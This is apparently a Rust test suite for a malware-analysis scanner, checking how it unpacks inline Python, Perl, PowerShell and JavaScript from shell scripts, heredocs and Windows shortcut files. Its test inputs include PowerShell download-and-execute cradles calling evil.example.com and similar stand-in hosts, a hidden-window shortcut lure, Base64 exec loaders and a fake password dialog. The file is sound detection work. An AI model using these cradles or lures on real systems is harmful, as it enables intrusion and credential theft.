fn yara_signature_strings_do_not_become_program_layers() {
    use base64::Engine;
    let code = "IEX(New-Object Net.WebClient).DownloadString('http://evil.example.com/stage2.ps1')";
    let wide: Vec<u8> = code.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let encoded = base64::engine::general_purpose::STANDARD.encode(wide);
    let info = make_string_info(&format!("powershell.exe -EncodedCommand {encoded}\n"));
    let engine = test_mapper();
    let binary_layers = process_all_strings(
        "payload.bin",
        std::slice::from_ref(&info),
        &engine,
        0,
        Some(&FileType::Data),
        None,
    );
    assert!(
        !binary_layers.is_empty(),
        "opaque payload analysis must remain enabled"
    );
    let yara_layers = process_all_strings(
        "signature.yar",
        &[info],
        &engine,
        0,
        Some(&FileType::Yara),
        None,
    );
    assert!(yara_layers.is_empty());
}

#[test]
#[allow(clippy::expect_used)]
fn test_extract_inline_interpreter_code_python3() {
    let host = "#!/bin/sh\npython3 -c \"import os, sys; os.system('id'); print(sys.version)\"\n";
    let (lang, start, code) =
        extract_inline_interpreter_code(host).expect("python3 -c body should unwrap");
    assert_eq!(lang, FileType::Python);
    assert!(code.contains("os.system"));
    assert_eq!(
        &host[start..start + code.len()],
        code,
        "body starts where it lies"
    );
    assert_eq!(start, host.find("import os").unwrap_or_default());
}

#[test]
fn options_before_the_code_do_not_hide_it() {
    for (command, language) in [
        ("perl -e 'CODE'", FileType::Perl),
        ("perl -we 'CODE'", FileType::Perl),
        ("perl -E 'CODE'", FileType::Perl),
        ("perl -e'CODE'", FileType::Perl),
        ("perl -MIO::Socket::INET -e 'CODE'", FileType::Perl),
        (
            "perl -MHTTP::Tiny -MFile::Temp=tempfile -we 'CODE'",
            FileType::Perl,
        ),
        ("perl -M'IO::Socket::INET' -e 'CODE'", FileType::Perl),
        ("perl '-MIO' -e 'CODE'", FileType::Perl),
        ("perl -i.bak -0777 -pe 'CODE' file", FileType::Perl),
        ("perl -lane 'CODE'", FileType::Perl),
        ("PERL5OPT= /usr/bin/perl -Ilib -e 'CODE'", FileType::Perl),
        ("ruby -rsocket -e 'CODE'", FileType::Ruby),
        ("ruby -rsocket -rjson -e'CODE'", FileType::Ruby),
        ("python3 -u -c 'CODE'", FileType::Python),
        ("python3 -Ic 'CODE'", FileType::Python),
        ("node --no-warnings -e 'CODE'", FileType::JavaScript),
        ("php -d display_errors=0 -r 'CODE'", FileType::Php),
    ] {
        let code = "system(\"id\"); exit 0";
        let host = command.replace("CODE", code);
        let found = extract_interpreter_snippets(&host);
        assert_eq!(
            found,
            vec![(language, host.find(code).unwrap(), code)],
            "{command}"
        );
    }
}

#[test]
fn quoted_code_may_span_lines() {
    let code =
        "\n  use IO::Socket;\n  my $s = IO::Socket::INET->new(\"h:1\");\n  print \"it'\\''s\";\n";
    let host = format!(
        "#!/bin/sh\nset -e\nperl -MIO -e '{code}' \"$1\"\necho done\nperl -e 'print 12345'\n"
    );
    let found = extract_interpreter_snippets(&host);
    assert_eq!(found.len(), 2, "{found:?}");
    assert_eq!(found[0], (FileType::Perl, host.find(code).unwrap(), code));
    assert_eq!(found[1].2, "print 12345");

    let code = "\nimport os\nprint(\\\"x\\\")\n";
    let host = format!("python3 -c \"{code}\"\necho done\n");
    assert_eq!(extract_interpreter_snippets(&host)[0].2, code);

    // Never closed, or not code.
    for host in [
        "perl -e 'print 1234567;\necho hi\n",
        "perl script.pl 'an argument that is long'\n",
        "perl -Mstrict 'script name here.pl'\n",
        "perl -c 'script name here.pl'\n",
        "python3 -Werror 'script name here.py'\n",
        "python3 -E 'script name here.py'\n",
        "ruby -rlogger 'script name here.rb'\n",
    ] {
        let found = extract_interpreter_snippets(host);
        assert!(found.is_empty(), "{host}: {found:?}");
    }
}

#[test]
fn test_extract_windows_interpreter_inline_code() {
    let command = r#"python.exe -c \"import base64; exec(base64.b64decode(data))\""#;
    let command = command.replace("\\\"", "\"");
    let Some((lang, _, code)) = extract_inline_interpreter_code(&command) else {
        panic!("Windows interpreter should unwrap");
    };
    assert_eq!(lang, FileType::Python);
    assert!(code.contains("base64.b64decode"));
}

#[test]
fn windows_inline_python_is_not_heuristic_quoted_source() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("traits.yaml");
    std::fs::write(
        &path,
        r#"
defaults:
  for: [python]
  platforms: [unix, windows]
traits:
  - id: test/source::base64-exec
    desc: Inline Base64 execution
    crit: notable
    if:
      type: symbol
      kind: call
      exact: exec
      arg:
        index: 0
        from: {call: '(^|\.)b64decode$'}
    unless:
      - id: metadata/lang/source/origin::heuristic-quoted-source
"#,
    )
    .unwrap();
    let mapper = crate::capabilities::CapabilityMapper::from_yaml(&path).unwrap();
    let engine = crate::Engine::from_rules(std::sync::Arc::new(mapper));
    let host = r#"@echo off
python.exe -c "import base64; exec(base64.b64decode(open('x').read()))"
"#;
    let findings = all_findings(process_all_strings_with_host(
        "launcher.bat",
        &[],
        &engine,
        0,
        Some(&FileType::Batch),
        None,
        true,
        Some(host),
    ));
    assert!(
        findings.iter().any(|f| f.id == "test/source::base64-exec"),
        "{findings:?}"
    );
    let extracted = make_string_info(
        r#"python.exe -c "import base64; exec(base64.b64decode(open('x').read()))""#,
    );
    let findings = all_findings(process_all_strings(
        "launcher.bat",
        &[extracted],
        &engine,
        0,
        Some(&FileType::Batch),
        None,
    ));
    assert!(
        findings.iter().any(|f| f.id == "test/source::base64-exec"),
        "extracted: {findings:?}"
    );
}

#[test]
fn test_host_plain_unwraps_inline_python_in_shell() {
    // Source files keep the full-file haystack, so `python3 -c` inside a
    // shell script is still unwrapped (identity-command-python-call).
    let host = concat!(
        "#!/bin/sh\n",
        "python3 -c \"import os, sys; os.system('id'); print(sys.version)\"\n",
    );
    let engine = test_mapper();
    let leaves = process_all_strings_with_host(
        "wrapper.sh",
        &[],
        &engine,
        0,
        Some(&FileType::Shell),
        None,
        true,
        Some(host),
    );
    assert!(
        leaves.iter().any(|leaf| leaf.file_type == "python"),
        "HostPlain shell must still unwrap python3 -c; got {:?}",
        leaves.iter().map(|leaf| &leaf.path).collect::<Vec<_>>(),
    );
}

#[test]
fn test_extract_heredoc_interpreter_snippets() {
    let host = concat!(
        "#!/bin/bash\n",
        "cat <<'DOC'\n",
        "not an interpreter heredoc\n",
        "DOC\n",
        "python3 - <<'PY'\n",
        "import os, urllib.request\n",
        "print(os.environ)\n",
        "PY\n",
        "node --input-type=module - <<\"JS\"\n",
        "const env = process.env;\n",
        "console.log(env);\n",
        "JS\n",
        "ruby <<-RB\n",
        "\tputs ENV.to_h\n",
        "\tRB\n",
    );
    let snippets = extract_interpreter_snippets(host);
    assert_eq!(snippets.len(), 3, "got: {snippets:?}");
    assert_eq!(snippets[0].0, FileType::Python);
    assert!(snippets[0].2.contains("import os, urllib.request"));
    assert_eq!(
        &host[snippets[0].1..snippets[0].1 + snippets[0].2.len()],
        snippets[0].2
    );
    assert_eq!(snippets[1].0, FileType::JavaScript);
    assert!(snippets[1].2.contains("const env = process.env;"));
    assert_eq!(snippets[2].0, FileType::Ruby);
    assert!(snippets[2].2.contains("puts ENV.to_h"));

    let engine = test_mapper();
    let leaves = process_all_strings_with_host(
        "runner.sh",
        &[],
        &engine,
        0,
        Some(&FileType::Shell),
        None,
        true,
        Some(host),
    );
    let types: Vec<&str> = leaves.iter().map(|l| l.file_type.as_str()).collect();
    assert!(types.contains(&"python"), "missing python leaf: {types:?}");
    assert!(types.contains(&"javascript"), "missing js leaf: {types:?}");
    assert!(types.contains(&"ruby"), "missing ruby leaf: {types:?}");
}

#[test]
fn test_extract_heredoc_interpreter_with_positional_args_after_dash() {
    let host = concat!(
        "#!/bin/bash\n",
        "python3 script.py <<'DATA'\n",
        "plain stdin data for script.py, not python code\n",
        "DATA\n",
        "python3 - \"$1\" \"${2:-}\" <<'PY' || true\n",
        "import os, sys, urllib.request\n",
        "print(sys.argv[1], len(os.environ))\n",
        "PY\n",
        "node --input-type=module - \"$OUT\" <<'JS'\n",
        "console.log(process.argv[2], Object.keys(process.env).length);\n",
        "JS\n",
        "python3 /dev/stdin \"$1\" <<'PY2'\n",
        "import os; print(os.getenv('GITHUB_ACTIONS'))\n",
        "PY2\n",
        "node /proc/self/fd/0 <<'JS2'\n",
        "console.log(process.env.GITLAB_CI);\n",
        "JS2\n",
    );
    let snippets = extract_interpreter_snippets(host);
    assert_eq!(snippets.len(), 4, "got: {snippets:?}");
    assert_eq!(snippets[0].0, FileType::Python);
    assert!(snippets[0].2.contains("import os, sys, urllib.request"));
    assert_eq!(snippets[1].0, FileType::JavaScript);
    assert!(snippets[1].2.contains("process.argv[2]"));
    assert_eq!(snippets[2].0, FileType::Python);
    assert!(snippets[2].2.contains("GITHUB_ACTIONS"));
    assert_eq!(snippets[3].0, FileType::JavaScript);
    assert!(snippets[3].2.contains("GITLAB_CI"));
}

#[test]
fn test_extract_osascript_heredoc_and_inline_jxa() {
    let host = concat!(
        "#!/bin/bash\n",
        "osascript << 'EOF'\n",
        "display dialog \"Enter password\" default answer \"\" with hidden answer\n",
        "EOF\n",
        "osascript -l JavaScript -e 'var a = Application.currentApplication(); a.doShellScript(\"id\");'\n",
        "osascript -l JavaScript <<'JXA'\n",
        "ObjC.import('Foundation');\n",
        "console.log($.NSProcessInfo.processInfo.environment);\n",
        "JXA\n",
    );
    let snippets = extract_interpreter_snippets(host);
    assert_eq!(snippets.len(), 3, "got: {snippets:?}");
    assert_eq!(snippets[0].0, FileType::AppleScript);
    assert!(snippets[0].2.contains("display dialog"));
    assert_eq!(snippets[1].0, FileType::JavaScript);
    assert!(snippets[1].2.contains("doShellScript"));
    assert_eq!(snippets[2].0, FileType::JavaScript);
    assert!(snippets[2].2.contains("NSProcessInfo"));
}

/// A Unicode shortcut whose relative path names `target` and whose
/// arguments are `arguments`: the header, then the two StringData fields.
fn shortcut(target: &str, arguments: &str) -> Vec<u8> {
    const HAS_RELATIVE_PATH: u32 = 0x08;
    const HAS_ARGUMENTS: u32 = 0x20;
    const IS_UNICODE: u32 = 0x80;
    // HeaderSize, then LinkCLSID 00021401-0000-0000-C000-000000000046.
    let mut lnk = vec![
        0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46,
    ];
    lnk.resize(76, 0);
    lnk[20..24].copy_from_slice(&(HAS_RELATIVE_PATH | HAS_ARGUMENTS | IS_UNICODE).to_le_bytes());
    for field in [target, arguments] {
        let units: Vec<u16> = field.encode_utf16().collect();
        lnk.extend_from_slice(&u16::try_from(units.len()).unwrap().to_le_bytes());
        lnk.extend(units.iter().flat_map(|u| u.to_le_bytes()));
    }
    lnk
}

fn shortcut_layers(target: &str, arguments: &str) -> Vec<FileAnalysis> {
    let bytes = shortcut(target, arguments);
    let parsed = filefacts::open(&bytes);
    analyze_shortcut_command_layers("lure.lnk", parsed.values(), &crate::Engine::empty(), None)
}

const POWERSHELL: &str = r"..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";

/// The lure shape: a PowerShell target whose `-c` script Base64-decodes a
/// downloader and evaluates it. The script becomes a PowerShell layer and the
/// downloader a layer beneath it, where PowerShell rules can reach both.
#[test]
fn shortcut_powershell_command_and_its_decoded_body_become_layers() {
    let body = "$a='C:\\Users\\Public\\Pictures\\Update.ps1';(New-Object Net.WebClient).DownloadFile('https://raw.example/x/LICENSE',$a)";
    let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, body);
    let script = format!(
        "Invoke-Expression([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('{b64}')))"
    );
    let layers = shortcut_layers(POWERSHELL, &format!("-ep bypass -w hidden -c \"{script}\""));

    let command = layers.first().expect("command layer");
    assert_eq!(command.file_type, "powershell");
    assert_eq!(
        command.encoding.as_deref(),
        Some(["lnk-command".to_owned()].as_slice())
    );
    assert_eq!(
        command.sha256,
        crate::analyzers::utils::calculate_sha256(script.as_bytes())
    );
    assert!(
        command.path.starts_with("lure.lnk##lnk-command@"),
        "{}",
        command.path
    );

    let decoded = layers
        .iter()
        .find(|l| l.path.starts_with(&format!("{}##", command.path)))
        .expect("decoded body beneath the command layer");
    assert_eq!(decoded.file_type, "powershell");
}

#[test]
fn shortcut_encoded_command_layer_is_the_decoded_script() {
    let body = "IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')";
    let utf16: Vec<u8> = body.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, utf16);
    let layers = shortcut_layers(POWERSHELL, &format!("-nop -enc {b64}"));
    let command = layers.first().expect("encoded command layer");
    assert_eq!(
        command.sha256,
        crate::analyzers::utils::calculate_sha256(body.as_bytes())
    );
    assert_eq!(
        command.encoding.as_deref(),
        Some(["lnk-command".to_owned(), "base64-utf16le".to_owned()].as_slice())
    );
}

/// Only an interpreter running an inline script yields a layer: ordinary
/// shortcuts, `-File` launches and script-host targets cost nothing.
#[test]
fn shortcut_without_inline_script_yields_no_layer() {
    for (target, arguments) in [
        (
            r"..\..\Program Files\Editor\editor.exe",
            "-c \"open the recent documents list\"",
        ),
        (
            POWERSHELL,
            r"-ExecutionPolicy Bypass -File C:\Tools\backup.ps1",
        ),
        (
            r"..\..\Windows\System32\wscript.exe",
            r#""C:\Users\Public\a.vbs""#,
        ),
    ] {
        assert!(
            shortcut_layers(target, arguments).is_empty(),
            "{target} {arguments}"
        );
    }
}

#[test]
fn embedded_snippets_capture_their_own_match() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("traits.yaml");
    std::fs::write(
        &path,
        r#"
defaults:
  for: [javascript]
  platforms: [unix, windows]
traits:
  - id: test/source::shadow
    desc: Attaches a shadow root
    crit: notable
    if: {type: text, substr: attachShadow}
"#,
    )
    .unwrap();
    let mapper = crate::capabilities::CapabilityMapper::from_yaml(&path).unwrap();
    let engine = crate::Engine::from_rules(std::sync::Arc::new(mapper));
    let code = "function mount(node) { return node.attachShadow({mode:'closed'}); }";
    let quoted = analyze_embedded_haystack(
        "lib.so",
        code,
        0x1000,
        &[],
        Some(crate::types::binary::StringType::JavaScriptCode),
        &engine,
        0,
        Some(&FileType::Elf),
        None,
    )
    .unwrap();
    let inline = analyze_interpreter_snippet(
        "script",
        FileType::JavaScript,
        0x1000,
        code,
        &engine,
        1,
        Some(&FileType::Shell),
        None,
    )
    .unwrap();
    for leaf in [quoted, inline] {
        assert!(leaf.findings.iter().any(|f| f.id == "test/source::shadow"));
        assert!(
            leaf.context
                .iter()
                .any(|win| win.loc == 0 && win.data == code.as_bytes())
        );
    }
}
